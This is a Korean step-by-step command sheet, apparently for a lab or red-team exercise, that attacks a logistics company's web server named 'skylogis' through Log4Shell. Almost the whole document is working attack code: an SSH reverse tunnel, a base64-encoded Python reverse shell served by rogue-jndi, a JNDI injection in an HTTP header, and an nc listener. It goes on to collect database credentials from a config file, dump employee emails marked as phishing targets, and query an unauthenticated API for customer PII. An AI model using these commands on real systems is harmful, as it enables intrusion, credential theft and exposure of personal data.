# Stage 1 — 복붙 명령어 모음

> 아래 명령을 순서대로 복사-붙여넣기. `<KALI_IP>`는 실습 시 Kali 공인 IP로 교체.

---

## 0. tmux 창 구성 (Kali)

```
tmux new-session -d -s stage1 -n tunnel
tmux new-window -t stage1 -n jndi
tmux new-window -t stage1 -n listener
tmux attach -t stage1
```

---

## 1. SSH 리버스 터널 (tmux:tunnel)

```
ssh -N -R 0.0.0.0:1389:localhost:1389 -R 0.0.0.0:8888:localhost:8888 -R 0.0.0.0:4444:localhost:4444 -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223
```

---

## 2. rogue-jndi (tmux:jndi)

```
PY="import socket,subprocess,os;s=socket.socket();s.connect((\"10.30.10.20\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])"
B64=$(echo -n "$PY" | base64 -w0)
java -jar /opt/rogue-jndi/target/RogueJndi-1.1.jar --command "python3 -c exec(__import__('base64').b64decode(b'${B64}').decode())" --hostname 10.30.10.20 --ldapPort 1389 --httpPort 8888
```

---

## 3. ncat 리스너 (tmux:listener)

```
nc -lvnp 4444
```

---

## 4. JNDI 페이로드 전송 (Kali 새 터미널)

```
curl -sk "https://skylogis.co/api/shipments?trackingNo=SL-202612-000001" -H 'X-Api-Version: ${jndi:ldap://10.30.10.20:1389/o=reference}' -o /dev/null -w "%{http_code}"
```

> tmux:jndi에 `Sending LDAP reference` + `Sending class` 로그 → tmux:listener에 셸 연결

---

## 5. 셸 정찰 (웹 EC2 리버스셸)

```
id
hostname
ip a
```

```
find / -name "*.properties" 2>/dev/null
```

> `/etc/skylogis/application.properties` 발견

```
cat /etc/skylogis/application.properties
```

> `spring.datasource.username=webapp_user` / `spring.datasource.password=W3bApp2025!` 확인
> `skylogis.customer-api.base-url=http://10.20.30.30:5000` 확인

---

## 6. DB 열거 (웹 EC2 리버스셸)

> ncat 셸에서는 interactive mysql이 멈추므로 `-e` 옵션으로 실행.

### 테이블 목록

```
mysql -h 10.20.30.20 -u webapp_user -p'W3bApp2025!' skylogis_db -e "show tables;"
```

### 거래처 정보

```
mysql -h 10.20.30.20 -u webapp_user -p'W3bApp2025!' skylogis_db -e "select * from partners;"
```

### 직원 정보 (피싱 대상)

```
mysql -h 10.20.30.20 -u webapp_user -p'W3bApp2025!' skylogis_db -e "select * from employees;"
```

### 접근 거부 확인 (ERROR 1142)

```
mysql -h 10.20.30.20 -u webapp_user -p'W3bApp2025!' skylogis_db -e "select * from shipment_recipients limit 1;"
mysql -h 10.20.30.20 -u webapp_user -p'W3bApp2025!' skylogis_db -e "select * from partner_accounts limit 1;"
```

---

## 7. API 서버 조회 (웹 EC2 리버스셸)

```
curl -s http://10.20.30.30:5000/api/customer/1
```

> 인증 없이 고객 PII 반환 확인

---

## 완료 확인

- [ ] 셸 획득 (skylogis uid)
- [ ] application.properties에서 DB 자격증명 확보
- [ ] employees 20명 이메일 확보
- [ ] shipment_recipients / partner_accounts 접근 거부
- [ ] API 서버 무인증 조회 확인
